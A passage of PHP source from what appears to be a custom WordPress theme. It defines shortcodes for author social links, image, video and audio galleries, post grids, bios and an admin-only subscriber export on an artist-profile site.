11.34-5.47 5.46-8.83 10.95-11.36 17.41-2.44 6.25-4.1 13.4-4.57 23.86-.47 10.48-.59 13.84-.59 40.53 0 26.7.12 30.04.59 40.52.48 10.47 2.14 17.61 4.57 23.86 2.52 6.47 5.88 11.95 11.35 17.41 5.47 5.47 10.95 8.84 17.42 11.35 6.26 2.43 13.41 4.09 23.88 4.57 10.49.47 13.84.59 40.56.59 26.72 0 30.06-.12 40.55-.6 10.48-.47 17.63-2.13 23.89-4.56 6.47-2.51 11.95-5.88 17.41-11.35 5.48-5.46 8.84-10.95 11.36-17.41 2.42-6.25 4.08-13.4 4.57-23.86.47-10.48.59-13.83.59-40.52 0-26.7-.12-30.05-.59-40.53-.49-10.47-2.15-17.61-4.57-23.86-2.52-6.47-5.88-11.95-11.36-17.41-5.47-5.47-10.94-8.83-17.42-11.34-6.27-2.43-13.42-4.08-23.9-4.56-10.49-.48-13.83-.6-40.55-.6zm-8.82 17.71c2.62 0 5.54 0 8.82 0 26.27 0 29.38.1 39.75.57 9.59.44 14.8 2.04 18.27 3.38 4.59 1.78 7.86 3.92 11.3 7.36 3.44 3.44 5.58 6.71 7.36 11.3 1.35 3.46 2.95 8.66 3.39 18.25.47 10.36.57 13.47.57 39.71 0 26.23-.1 29.35-.57 39.71-.44 9.58-2.04 14.79-3.39 18.25-1.78 4.58-3.92 7.85-7.36 11.29-3.44 3.44-6.71 5.57-11.3 7.35-3.47 1.35-8.68 2.95-18.27 3.39-10.37.47-13.48.57-39.75.57-26.27 0-29.38-.1-39.75-.57-9.59-.44-14.8-2.04-18.27-3.39-4.59-1.78-7.87-3.91-11.31-7.35-3.44-3.44-5.58-6.71-7.36-11.3-1.35-3.46-2.95-8.66-3.39-18.25-.47-10.36-.57-13.47-.57-39.72 0-26.25.1-29.35.57-39.71.44-9.59 2.04-14.79 3.39-18.25 1.78-4.59 3.92-7.86 7.36-11.3 3.44-3.44 6.72-5.57 11.31-7.36 3.47-1.35 8.68-2.95 18.27-3.39 9.07-.41 12.59-.53 30.92-.55zm61.34 16.32c-6.52 0-11.8 5.28-11.8 11.79 0 6.51 5.28 11.8 11.8 11.8 6.52 0 11.8-5.28 11.8-11.8 0-6.51-5.28-11.8-11.8-11.8zm-52.51 13.78c-27.9 0-50.52 22.6-50.52 50.48 0 27.88 22.62 50.47 50.52 50.47s50.51-22.59 50.51-50.47c0-27.88-22.61-50.48-50.51-50.48zm0 17.72c18.11 0 32.79 14.67 32.79 32.76 0 18.1-14.68 32.77-32.79 32.77-18.11 0-32.79-14.67-32.79-32.77 0-18.1 14.68-32.76 32.79-32.76z" fill="#fff"/></svg><span class="wp-block-social-link-label screen-reader-text">Instagram</span></a> ';
    }
    if ($tiktok) {
        $output .= '<a href="' . esc_url($tiktok) . '" target="_blank" class="wp-block-social-link-anchor"><svg class="instasvg" height="30" xmlns="http://www.w3.org/2000/svg" viewBox="-0.3 -3.1 42.7 42.1"><g fill="none"><path fill="#00f2ea" d="M14 15.6v-1.5A13.1 13.1 0 0 0 12.3 14C5.5 14 0 19.2 0 25.5 0 29.5 2.1 32.9 5.3 35c-2.1-2.1-3.3-4.9-3.3-7.9 0-6.3 5.4-11.4 12-11.5"/><path fill="#00f2ea" d="M14.3 32c2.9 0 5.2-2.3 5.3-5.1l.01-25.3h4.65A8.72 8.72 0 0 1 24.2 0h-6.4L17.7 25.3c-.1 2.8-2.5 5.1-5.3 5.1a5.3 5.3 0 0 1-2.5-.6A5.34 5.34 0 0 0 14.3 32m18.7-21.8V8.8a8.8 8.8 0 0 1-4.8-1.4A8.85 8.85 0 0 0 33 10.2"/><path fill="#ff004f" d="M28 7.7A8.63 8.63 0 0 1 25.8 2h-1.7A8.74 8.74 0 0 0 28 7.7M12.3 20c-2.9 0-5.3 2.4-5.3 5.3a5.27 5.27 0 0 0 2.9 4.7 5.2 5.2 0 0 1-1-3.1c.003-2.91 2.385-5.27 5.325-5.27.55 0 1.075.09 1.572.24v-6.4a11.72 11.72 0 0 0-1.57-.11c-.09 0-.18.006-.27.007v4.92a5.286 5.286 0 0 0-1.57-.24"/><path fill="#ff004f" d="M32.15 11v4.88a15.15 15.15 0 0 1-8.81-2.81V25.84c0 6.38-5.23 11.57-11.66 11.57-2.49 0-4.79-.78-6.68-2.1A11.67 11.67 0 0 0 13.53 39c6.43 0 11.66-5.19 11.66-11.56V14.67A15.15 15.15 0 0 0 34 17.48v-6.28A8.87 8.87 0 0 1 32.15 11"/><path fill="#fff" d="M23.98 25.42V12.63A15.74 15.74 0 0 0 33 15.45v-4.89a9.08 9.08 0 0 1-4.91-2.82C26.02 6.43 24.59 4.36 24.13 2h-4.75l-.01 25.22c-.11 2.82-2.5 5.09-5.44 5.09-1.75 0-3.4-.82-4.42-2.2-1.79-.91-2.92-2.72-2.92-4.68 0-2.92 2.44-5.29 5.45-5.29.56 0 1.1.09 1.61.24v-4.93C7.2 15.59 2 20.72 2 27.02c0 3.05 1.22 5.81 3.2 7.89A12.11 12.11 0 0 0 12.04 37c6.58 0 11.93-5.2 11.93-11.58"/></g></svg><span class="wp-block-social-link-label screen-reader-text">Tiktok</span></a>';
    }
    if ($linkedin) {
        $output .= '<a href="' . esc_url($linkedin) . '" target="_blank" class="wp-block-social-link-anchor"><svg width="40" height="40" xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24"><path fill="#0077B5" d="M19.7,3H4.3C3.6,3,3,3.6,3,4.3v15.4C3,20.4,3.6,21,4.3,21h15.4c0.7,0,1.3-0.6,1.3-1.3V4.3C21,3.6,20.4,3,19.7,3z M8.3,18.3H5.7V9.7h2.7V18.3z M7,8.6C6.1,8.6,5.5,7.9,5.5,7c0-0.9,0.7-1.5,1.5-1.5c0.9,0,1.5,0.7,1.5,1.5C8.6,7.9,7.9,8.6,7,8.6zM18.3,18.3h-2.7v-4.2c0-1,0-2.3-1.4-2.3c-1.4,0-1.6,1.1-1.6,2.2v4.2H10V9.7h2.6v1.2h0c0.4-0.7,1.2-1.4,2.5-1.4c2.7,0,3.2,1.8,3.2,4.1L18.3,18.3L18.3,18.3z"/></svg><span class="wp-block-social-link-label screen-reader-text">LinkedIn</span></a>';
    }
	if ( $output != '' ) {
		$open = '<div class="author-social-links">';
		$output = $open . $output . '</div>';
	}

    return $output;
}
add_shortcode('author_social_links', 'author_social_links_shortcode');

// Shortcode to display images in a specific order
function display_ordered_gallery($atts) {
    $atts = shortcode_atts(array(
        'user_id' => get_current_user_id(),
        'category' => 'gallery',
        'limit' => 0,
        'columns' => 3,
        'size' => 'medium'
    ), $atts);
    
    $images = get_ordered_profile_images($atts['user_id'], $atts['category'], $atts['limit']);
    
    if (empty($images)) {
        if ( $is_own_profile ) {
            return '<p class="own_profile">' . do_shortcode( '[edit_profile tab="images"]' ) . '. Your ' . $atts['category'] . ' images will appear here.</p>';
        } else {
            return '';
        }
    }
    
    $output = '<div class="ordered-gallery columns-' . $atts['columns'] . '">';
    foreach ($images as $image) {
        $output .= '<div class="gallery-item" data-order="' . $image['menu_order'] . '">';
        $output .= '<img src="' . esc_url($image['thumb'][0]) . '" alt="' . esc_attr($image['title']) . '">';
        $output .= '</div>';
    }
    $output .= '</div>';
    
    return $output;
}
add_shortcode('ordered_gallery', 'display_ordered_gallery');

function author_profile_image_gallery_shortcode($atts) {
	global $gallery_image_urls;
	global $hands_image_urls;
	global $vehicle_image_urls;
	global $other_image_urls;

	$author_id = get_the_author_meta('ID');
	$current_user_id = get_current_user_id();

	$atts = shortcode_atts(
		array(
			'category' => 'gallery',
			'orderby'  => 'menu_order',
			'order'    => 'ASC',
		), 
		$atts, 
		'author_profile_image_gallery'
	);

	// Category limits
	$limits = array(
		'gallery' => 6,
		'hands'   => 2,
		'vehicle' => 2,
		'other'   => 12,
	);

	$limit = isset($limits[$atts['category']]) ? $limits[$atts['category']] : 12;

	// Query images
	$args = array(
		'post_type'      => 'attachment',
		'posts_per_page' => $limit,
		'author'         => $author_id,
		'post_status'    => 'inherit',
		'post_mime_type' => 'image',
		'orderby'        => $atts['orderby'],
		'order'          => $atts['order'],
		'tax_query'      => array(
			array(
				'taxonomy' => 'profile_media_cat',
				'field'    => 'slug',
				'terms'    => $atts['category'],
			),
		),
	);

	$query = new WP_Query($args);

	if (!$query->have_posts()) {
		if ($author_id === $current_user_id && current_user_can('upload_files')) {
			$edit_url = get_edit_profile_url($author_id) . '#images-tab';
			return '<p class="own_profile">' . do_shortcode( '[edit_profile tab="images"]' ) . '. Your ' . $atts['category'] . ' images will appear here.</p>';
		}
		return '';
	}

	// Build gallery items
	$items = '';
	$index = 0;

	while ($query->have_posts()) {
		$query->the_post();
		$attachment_id = get_the_ID();
		$thumb_url = wp_get_attachment_image_url($attachment_id, 'medium') ?: wp_get_attachment_image_url($attachment_id, 'thumbnail');
		$full_url = wp_get_attachment_url($attachment_id);
		
		// Store in global array
		$image_data = array(
			'thumb' => $thumb_url,
			'full'  => $full_url,
			'title' => get_the_title(),
			'id'    => $attachment_id
		);

		// Add to appropriate global array
		$global_var = $atts['category'] . '_image_urls';
		if (isset($$global_var) && is_array($$global_var)) {
			array_push($$global_var, $image_data);
		}
		
		$display_name = get_post_meta($attachment_id, '_profile_display_name', true);
		
		if (!empty($display_name)) {
			$title_to_display = esc_attr($display_name);
		} else {
			$title_to_display = get_the_title($attachment_id);
		}

		// Build item HTML
		$items .= sprintf(
			'<div class="gallery-item" data-index="%d">
				<a href="#" class="gallery-link" data-full="%s" data-title="%s">
					<img src="%s" alt="%s">
				</a>
			</div>',
			$index,
			esc_url($full_url),
			$title_to_display,
			esc_url($thumb_url),
			$title_to_display
		);

		$index++;
	}

	wp_reset_postdata();

	// Return gallery HTML
	return sprintf(
		'<div class="profile-gallery %s-gallery" data-category="%s">
			<div class="gallery-grid">%s</div>
		</div>',
		esc_attr($atts['category']),
		esc_attr($atts['category']),
		$items
	);
}
add_shortcode('author_profile_image_gallery', 'author_profile_image_gallery_shortcode');

function author_bio_shortcode($atts) {
    // Get the current author ID
    $current_user_id = get_current_user_id();
    $author_id = get_the_author_meta('ID');
    
    // Get the author's name and bio
    $author_name = get_the_author_meta('display_name', $author_id);
    $author_bio = get_the_author_meta('description', $author_id);
    
    // Return the formatted author bio
    if (!empty($author_bio)) {
        return '<div class="author-profile-galleryauthor-bio"><h3>About ' . esc_html($author_name) . '</h3><div class="bio-container"><p id="authorBio" class="collapsed">' . nl2br(esc_html($author_bio)) . '</p><button id="toggleBio" class="wp-element-button">Show More</button></div></div>';
    } else {
		if ($author_id === $current_user_id) {
			$new_media_url = home_url('/dj/wp-admin/profile.php');
			return '<p class="own_profile">' . do_shortcode( '[edit_profile tab="personal"]' ) . '. Your bio will appear here.</p>';
		} else {
			return ''; // Don't display anything for other users
		}
    }
}
add_shortcode('author_bio', 'author_bio_shortcode');

function admin_posts_grid_shortcode($atts) {
    $atts = shortcode_atts(array(
        'posts_per_page' => 6,
        'author_id'      => 1,
       'paged'          => get_query_var('paged') ? get_query_var('paged') : 1
    ), $atts);

    $args = array(
        'post_type'      => 'post',
        'posts_per_page' => $atts['posts_per_page'],
        'post_status'    => 'publish',
        'author'         => $atts['author_id'],
        'paged'          => $atts['paged'],
        'meta_query' => [
        	['key' => '_is_featured', 'value' => '1']
    	],
        'category__not_in' => array(1),
    	'offset' => 1
    );

    $query = new WP_Query($args);
    $max_pages = $query->max_num_pages;
	?>

	<?php
    ob_start();

    if ($query->have_posts()) {
//        echo '<div id="author-posts-container" data-author-id="' . esc_attr($atts['author_id']) . '"><h3>Posts<span id="page_no_top" class="page_no page_no_top" data-page="' . $atts['paged'] . '">Page ' . $atts['paged'] . '</span></h3><div class="author-posts-grid post-grid">';
        echo '<div id="author-posts-container" data-author-id="' . esc_attr($atts['author_id']) . '">';
		//echo '<h3>Posts</h3>';
		echo '<div class="author-posts-grid post-grid">';

        while ($query->have_posts()) {
            $query->the_post();
			$post_id = get_the_ID();
			$descriptor = '<p>' . get_post_meta( get_the_ID(), '_featured_tagline', true ) . '</p>';
            $image = get_the_post_thumbnail_url(get_the_ID(), 'medium') ?: 'https://www.yendis.co.uk/dj/wp-content/uploads/2025/03/landscape-placeholder.svg';
            $post_tags = get_the_tag_list('<div class="post-tags"><span>Tags: </span>', ', ', '</div>');
            $date = get_the_date();
			
			$categories_list = get_the_category_list(', ', '', $post_id);
			if ($categories_list) {
				// Check if there's more than one category
				$categories = get_the_category($post_id);
				$label = (count($categories) > 1) ? 'Categories: ' : 'Category: ';

				$post_categories = '<div class="post-tags"><span>' . $label . '</span>' . 
								   $categories_list . '</div>';
			} else {
				$post_categories = '';
			}
			
			echo '<div class="post-item fade-in">';
            echo '<a href="' . get_permalink() . '">';
            echo '<img src="' . esc_url($image) . '" alt="' . esc_attr(get_the_title()) . '">';
            echo '<div class="post-content">';
            echo '<h3>' . get_the_title() . '</h3>';
            echo $descriptor;
            echo '</div>';
            echo '</a>';
            echo '<p class="post-meta">' . $post_categories . '</p>';
//                  // Try different methods
//                $method1 = get_the_category_list(', ', '', $post_id);
//                $method2 = wp_get_post_categories($post_id, array('fields' => 'names'));
//                $method3 = get_the_category_list('<div class="post-categories"><span>Categories: </span>', ', ', '</div>', $post_id);
//                
//                echo '<div style="background: #e0e0ff; padding: 5px; font-size: 12px;">';
//                echo 'Method 1: ' . ($method1 ?: 'Empty') . '<br>';
//                echo 'Method 2: ' . (is_array($method2) ? implode(', ', $method2) : 'Empty') . '<br>';
//                echo 'Method 3: ' . ($method3 ?: 'Empty');
          echo '</div>';
        }
        echo '</div>';
        
        // AJAX Pagination
//        echo '<div class="pagination-container">';
//        echo '<button id="prev-page" class="prev-page pagination-btn" data-page="' . max(1, $atts['paged'] - 1) . '" ' . ($atts['paged'] <= 1 ? 'disabled' : '') . '>â† Previous</button>';
//        echo '<span id="pagno" class="page_no" data-page="' . $atts['paged'] . '">Page ' . $atts['paged'] . '</span>';
//        echo '<button id="next-page" class="next-page pagination-btn" data-page="' . ($atts['paged'] + 1) . '" ' . ($atts['paged'] >= $max_pages ? 'disabled' : '') . '>Next â†’</button>';
//        echo '</div>';
		echo '</div>';
        
        wp_reset_postdata();
    } else {
        echo '<p>No posts found.</p>';
    }

    return ob_get_clean();
}
add_shortcode('admin_posts_grid', 'admin_posts_grid_shortcode');

function author_posts_grid_shortcode($atts) {

	$author_id = get_queried_object_id();
	$author    = get_user_by( 'id', $author_id );
	$is_own_profile = get_current_user_id() === $author_id;
	
	$atts = shortcode_atts(array(
        'mode'           => 'auto', // auto | a | b
        'posts_per_page' => 6,
        'author_id'      => get_the_author_meta('ID'),
        'paged'          => 1
    ), $atts);

    // Get current page from URL parameter or AJAX
    $paged = isset($_GET['paged']) ? intval($_GET['paged']) : 1;
    if (defined('DOING_AJAX') && DOING_AJAX && isset($_REQUEST['paged'])) {
        $paged = intval($_REQUEST['paged']);
    }
    $atts['paged'] = $paged;

    $mode = strtolower($atts['mode'] ?? 'a');

    $meta_query = [];
    $post_type  = 'post';

    if ($mode === 'a') {
        // MODE A: pinned canon only
        $post_type = 'canon';
        $meta_query = [
            [
                'key'     => '_canon_pinned',
                'value'   => '1',
                'compare' => '='
            ]
        ];
    } elseif ($mode === 'b') {
        // MODE B: non-pinned, non-canon (blog posts)
        $post_type = 'post';
        $meta_query = [
            'relation' => 'OR',
            [
                'key'     => '_canon_pinned',
                'value'   => '1',
                'compare' => '!='
            ],
            [
                'key'     => '_canon_pinned',
                'compare' => 'NOT EXISTS'
            ]
        ];
    }

    $args = array(
        'post_type'      => $post_type,
        'posts_per_page' => $atts['posts_per_page'],
        'post_status'    => 'publish',
        'author'         => $atts['author_id'],
        'paged'          => $atts['paged'],
    );

    if (!empty($meta_query)) {
        $args['meta_query'] = $meta_query;
    }

    $query = new WP_Query($args);
    $max_pages = $query->max_num_pages;

    ob_start();

    if ($query->have_posts()) {

        if ($mode === 'a') {
            echo '<div id="select-author-posts-container" data-author-id="' . esc_attr($atts['author_id']) . '"><h3>Selected Works</h3><div class="author-posts-grid post-grid">';
        } else {
            echo '<div id="author-posts-container" data-author-id="' . esc_attr($atts['author_id']) . '" data-posts-per-page="' . esc_attr($atts['posts_per_page']) . '" data-mode="b"><h3>Works<span id="page_no_top" class="page_no page_no_top">Page ' . $atts['paged'] . '</span></h3><div class="author-posts-grid post-grid">';
        }

        while ($query->have_posts()) {
            $query->the_post();

            $content = get_the_content();
            preg_match(
                '#<!--\s+wp:embed\s+\{[^}]*"url":"([^"]+youtube[^"]+)"#i',
                $content,
                $matches
            );
            $youtube_url   = $matches[1] ?? null;
            $youtube_embed = null;

            if ($youtube_url) {
                if (preg_match('#youtube\.com/shorts/([^?&/]+)#', $youtube_url, $m)) {
                    $youtube_embed = 'https://www.youtube.com/embed/' . $m[1];
                } elseif (preg_match('#youtu\.be/([^?&/]+)#', $youtube_url, $m)) {
                    $youtube_embed = 'https://www.youtube.com/embed/' . $m[1];
                } elseif (preg_match('#v=([^?&/]+)#', $youtube_url, $m)) {
                    $youtube_embed = 'https://www.youtube.com/embed/' . $m[1];
                }
            }

            $descriptor = get_post_meta(get_the_ID(), '_pinned_tagline', true);
            $image = get_the_post_thumbnail_url(get_the_ID(), 'medium') ?: 'https://www.yendis.co.uk/dj/wp-content/uploads/2025/03/landscape-placeholder.svg';

            echo '<div class="post-item fade-in">';
            $video_attr = '';
            $link_href  = esc_url($image);

            if ($mode === 'a' && $youtube_embed) {
                $video_attr = ' data-video="' . esc_url($youtube_embed) . '"';
                $link_href  = '#';
            }

            echo '<a href="' . ($mode === 'b' ? get_permalink() : $link_href) . '"' . $video_attr . '>';
            echo '<img class="' . ($mode === 'a' ? 'profile-clickable' : '') . '" src="' . esc_url($image) . '" alt="' . esc_attr(get_the_title()) . '">';
            echo '<div class="post-content"><h3>' . esc_html(get_the_title()) . '</h3></div>';
            echo '</a>';

            if ($descriptor) {
                echo '<div class="work-descriptor">' . esc_html($descriptor) . '</div>';
            }

            echo '</div>'; // .post-item
        }

        echo '</div>'; // .author-posts-grid

        if ($mode === 'b') {
            // AJAX Pagination
            echo '<div class="pagination-container">';
            echo '<button id="prev-page" class="prev-page pagination-btn" data-page="' . max(1, $atts['paged'] - 1) . '" ' . ($atts['paged'] <= 1 ? 'disabled' : '') . '>&larr; Previous</button>';
            echo '<span id="pagno" class="page_no" data-page="' . $atts['paged'] . '">Page ' . $atts['paged'] . ' of ' . $max_pages . '</span>';
            echo '<button id="next-page" class="next-page pagination-btn" data-page="' . ($atts['paged'] + 1) . '" ' . ($atts['paged'] >= $max_pages ? 'disabled' : '') . '>Next &rarr;</button>';
            echo '</div>';
        }

        echo '</div>'; // main container
        wp_reset_postdata();

    } else {
		if ( $is_own_profile ) {
			if ($mode === 'a') {
				echo '<p class="own_profile">Your <strong>selected</strong> Canon content will appear here.</p>';
			}
			else 
			{
				echo '<p class="own_profile">' . do_shortcode( '[edit_profile tab="media" subtab="audio"]' ) . '. Your uploaded audio clips will appear here.</p>';
			}
		} else
		{
        	echo '';
		}
    }

    return ob_get_clean();
}
add_shortcode('author_posts_grid', 'author_posts_grid_shortcode');

function author_profile_video_gallery_shortcode($atts) {
    // Get the current author ID
    $author_id = get_the_author_meta('ID');
    $current_user_id = get_current_user_id();
	// echo '$current_user_id = ' . $current_user_id . '. $author_id = ' . $author_id; 

    // Set default attributes
    $atts = shortcode_atts(
        array(
            'posts_per_page' => 2, // Limit to 4 videos by default
            'category'       => 'gallery', // Default category to 'Gallery'
            'default_poster' => 'https://www.yendis.co.uk/dj/wp-content/uploads/2025/03/landscape-placeholder.svg', // Default fallback image
        ), 
        $atts, 
        'author_profile_video_gallery'
    );

    // Query for media attachments (videos) owned by the author and assigned to the 'Gallery' category
    $args = array(
        'post_type'      => 'attachment',
        'posts_per_page' => $atts['posts_per_page'],
        'author'         => $author_id,
        'post_status'    => 'inherit', // Media are usually in 'inherit' status
        'post_mime_type' => 'video', // Only fetch video files
		'orderby' => 'date',
		'order'   => 'DESC',
        'tax_query' => array(
            array(
                'taxonomy' => 'profile_media_cat',
                'field'    => 'slug',
                'terms'    => $atts['category'], // Filter by 'Gallery' category
            ),
        ),
    );

    // Execute the query to get video media
    $query = new WP_Query($args);

    // Start building the HTML output
    if ($query->have_posts()) {
        $output = '';
		$flex = '';
        while ($query->have_posts()) {
            $query->the_post();

			// Get video URL
            $video_url = wp_get_attachment_url(get_the_ID());
            $video_title = get_the_title();
			$mime_type = get_post_mime_type( get_the_ID() );
			$poster_url = get_the_post_thumbnail_url(get_the_ID(), 'full');

			if (empty($poster_url)) {
				$post_thumbnail_url = $atts['default_poster'];
			}
			$flex = $query->found_posts > 1 ? 49 : 100;
			$number_style = $query->found_posts > 1 ? 'num_style_padding_one' : 'num_style_padding_two';
			$reels_plural = $query->found_posts > 1 ? 's' : '';

            // Generate HTML for each video in the gallery
            $output .= '<div class="video-item ' . $number_style . '" style="flex-basis: ' . $flex . '%;" count="' . $query->found_posts . '">';
            $output .= '<video class="author-video" controls width="100%" poster="' . esc_url($poster_url) . '"><source src="' . esc_url($video_url) . '" type="' . esc_attr($mime_type) . '">Your browser does not support the video tag.</video></div>';

            // Reset post data for the image query
            wp_reset_postdata();
        }

		if ( $output != '' ) {
			$open = '<div class="Wt" style="display: flex; flex-wrap: wrap;"><h3>Reel' . $reels_plural . '</h3>';
			$output = $open . $output . '</div>';
		}

        // Reset post data for the video query
        wp_reset_postdata();

        return $output;
    } else {
		if ($author_id === $current_user_id) {
			$new_media_url = home_url('/dj/wp-admin/media-new.php');
			return '<p>Your show reel will appear here. <a href="' . $new_media_url . '">Click here to add one.</a></p>';
		} else {
			return ''; // Don't display anything for other users
		}
    }
}
add_shortcode('author_profile_video_gallery', 'author_profile_video_gallery_shortcode');

function author_profile_image_shortcode($atts) {
    $atts = shortcode_atts(
        array('user_id' => get_query_var('author'), 'size' => 150), 
        $atts
    );

    if (!$atts['user_id']) {
        return 'User not found.';
    }

    $img_url = wp_get_attachment_image_url(get_user_meta($atts['user_id'], 'dj_metronet_image_id', true), '');
    if (!$img_url) {
        $img_url = 'https://www.yendis.co.uk/dj/wp-content/uploads/2025/03/landscape-placeholder.svg';
    }

    $avatar_img = '<img id="profile-img" 
                        class="author-img profile-clickable avatar avatar-350 photo avatar-default" 
                        src="' . esc_url($img_url) . '" 
                        alt="" 
                        height="' . esc_attr($atts['size']) . '" 
                        width="' . esc_attr($atts['size']) . '">';

    // Wrap in <a> for modal
    return '<a href="#" data-image="' . esc_url($img_url) . '">' . $avatar_img . '</a>';
}
add_shortcode('user_image', 'author_profile_image_shortcode');

function copyright_message() {

    if (current_user_can('activate_plugins')) {
        //
    }
    $outage = '
    <div class="wp-block-column has-base-background-color has-background is-layout-flow wp-block-column-is-layout-flow" style="padding-top:var(--wp--preset--spacing--30);padding-right:var(--wp--preset--spacing--30);padding-bottom:var(--wp--preset--spacing--30);padding-left:var(--wp--preset--spacing--30)">
    <p><strong>On use</strong><br />
Work here is shared to be read and watched &dash; not reproduced or performed without permission.</p></div>';
    //return $outage . do_shortcode( '[conversation_form]' );
	return $outage;
}
add_shortcode('copyrightmessage', 'copyright_message');

function author_audio_players_shortcode($atts) {
    if (!is_author()) {
        return '<p>This shortcode only works on author archive pages.</p>';
    }

    $atts = shortcode_atts(array(
        'limit' => 3,
        'mode'  => 'auto', // auto | a | b
    ), $atts);

    $mode = strtolower($atts['mode']);
    
    if ($mode === 'a') {
        $limit = 1;
    } elseif ($mode === 'b') {
        $limit = 999;
    } else {
        $limit = intval($atts['limit']);
    }
    
    if ($limit <= 0) return '';

    $author = get_queried_object();
    if (!$author || !isset($author->ID)) {
        return '<p>Author not found.</p>';
    }

    $author_id = $author->ID;
    $is_own_profile = get_current_user_id() === $author_id;

    $args = array(
        'post_type'      => 'post',
        'posts_per_page' => -1,
        'author'         => $author->ID,
        'category_name'  => 'sounding',
        'post_status'    => 'publish',
        'orderby'        => 'date',
        'order'          => 'DESC',
    );

    $posts = get_posts($args);
    if (empty($posts)) {
        if ( $is_own_profile ) {
            return '<p class="own_profile">' . do_shortcode( '[edit_profile tab="media" subtab="audio"]' ) . '. Your <strong>selected</strong> audio clips will appear here.</p>';
        } else {
            return '';
        }
    }

    // Get the excluded audio identifier from Mode A
    $excluded_audio_key = 'author_audio_excluded_' . $author_id;
    $excluded_audio = get_transient($excluded_audio_key);
    
    // If excluded audio is not set and we're in Mode B, we need to get it first
    if ($mode === 'b' && false === $excluded_audio) {
        // We need to find what would be selected in Mode A
        foreach ($posts as $post) {
            if (preg_match_all('/\[audioPlayer\s+filename="([^"]+)"\s+title="([^"]*)"\]/', $post->post_content, $matches, PREG_SET_ORDER)) {
                foreach ($matches as $shortcode_parts) {
                    $filename = $shortcode_parts[1];
                    $title = $shortcode_parts[2];
                    $excluded_audio = md5($filename . $title);
                    set_transient($excluded_audio_key, $excluded_audio, HOUR_IN_SECONDS);
                    break 2; // Break out of both loops
                }
            }
        }
    }

    $output = '<div class="author-audio-players"><h3>Voice</h3>';
    $player_count = 0;

    foreach ($posts as $post) {
        if ($player_count >= $limit) break;

        // Find [audioPlayer filename="..." title="..."]
        if (preg_match_all('/\[audioPlayer\s+filename="([^"]+)"\s+title="([^"]*)"\]/', $post->post_content, $matches, PREG_SET_ORDER)) {
            $post_output = '';
            foreach ($matches as $shortcode_parts) {
                if ($player_count >= $limit) break;

                $filename = esc_attr($shortcode_parts[1]);
                $title = esc_attr($shortcode_parts[2]);
                $audio_identifier = md5($filename . $title);
                
                // Logic for Mode A: Select the first one and store it
                if ($mode === 'a') {
                    if ($player_count === 0) {
                        // This is the first audio in Mode A, store it
                        set_transient($excluded_audio_key, $audio_identifier, HOUR_IN_SECONDS);
                        $shortcode = '[audioPlayer filename="' . $filename . '" title="' . $title . '"]';
                        $post_output .= do_shortcode($shortcode);
                        $player_count++;
                    }
                    continue;
                }
                
                // Logic for Mode B: Skip the excluded audio
                if ($mode === 'b' && $excluded_audio === $audio_identifier) {
                    continue; // Skip the audio that was selected in Mode A
                }
                
                // For auto mode or Mode B (after filtering)
                $shortcode = '[audioPlayer filename="' . $filename . '" title="' . $title . '"]';
                $post_output .= do_shortcode($shortcode);
                $player_count++;
            }

            if (!empty($post_output)) {
                $output .= $post_output;
            }
        }
    }

    $output .= '</div>';
    
    // If no players were found (especially for Mode B after filtering)
    if ($player_count === 0) {
        if ($mode === 'b') {
            // Clear the transient if Mode B has no content (all filtered out)
            delete_transient($excluded_audio_key);
            
            if ($is_own_profile) {
                return '<p class="own_profile">No additional audio content available.</p>';
            } else {
                return '';
            }
        } else if ($mode === 'a') {
            // Clear the transient if Mode A has no content
            delete_transient($excluded_audio_key);
            
            if ($is_own_profile) {
                return '<p class="own_profile">No audio content available for Mode A.</p>';
            } else {
                return '';
            }
        }
    }
    
    return $output;
}
add_shortcode('author_audio_players', 'author_audio_players_shortcode');

function audio_player($atts) {
    static $instance_id = 0;
    $instance_id++;

	global $wpdb;
    $atts = shortcode_atts(
        array(
            'filename' => '',
            'title' => ''
        ),
        $atts
    );

    $filename = $atts['filename'];
    $title_text = $atts['title'];
    $unique_id = $filename . '-' . $instance_id;

    $title_html = $title_text !== '' ? '<span class="cp-title">' . esc_html($title_text) . '</span>' : '';

	return '<div class="voice-card author-profile-summary" data-src-m4a="https://www.yendis.co.uk/Player/' . esc_attr($filename) . '.m4a" data-src-ogg="https://www.yendis.co.uk/Player/' . esc_attr($filename) . '.ogg"><button class="voice-toggle" aria-pressed="false"><svg viewBox="0 0 100 100" class="voice-ring"><circle cx="50" cy="50" r="45" /><polygon class="icon-play" points="42,35 70,50 42,65" /><rect class="icon-stop" x="38" y="38" width="24" height="24" /></svg></button><div class="voice-meta"><span class="voice-title">' . $title_html . '</span><span class="voice-time">0:00</span></div><div class="voice-audio-container"><audio preload="metadata"></audio></div></div>';
	
}
add_shortcode('audioPlayer', 'audio_player');

function get_subscribers() {
    $path1 = preg_replace('/wp-content(?!.*wp-content).*/','',__DIR__);
    include($path1.'wp-load.php');


    if (current_user_can('activate_plugins')) {

        global $wpdb;
        $ssm_db = $wpdb->prefix.'sfba_subscribers_lists';
        $ssm_results_to_write = $wpdb->get_results( 
            "
            SELECT *
            FROM $ssm_db
            "
        );
        $all_data = '';
        foreach ($ssm_results_to_write as $res) {
            $res_ID  = $res->id;
            $res_name  = $res->name;
            $res_email  = $res->email;


            $current_row = $res_ID.' , '.$res_name.' , '.$res_email. PHP_EOL;
            $all_data = $all_data." ".$current_row;
        }
    }
    return $all_data;
}
add_shortcode('getsubscribers', 'get_subscribers');

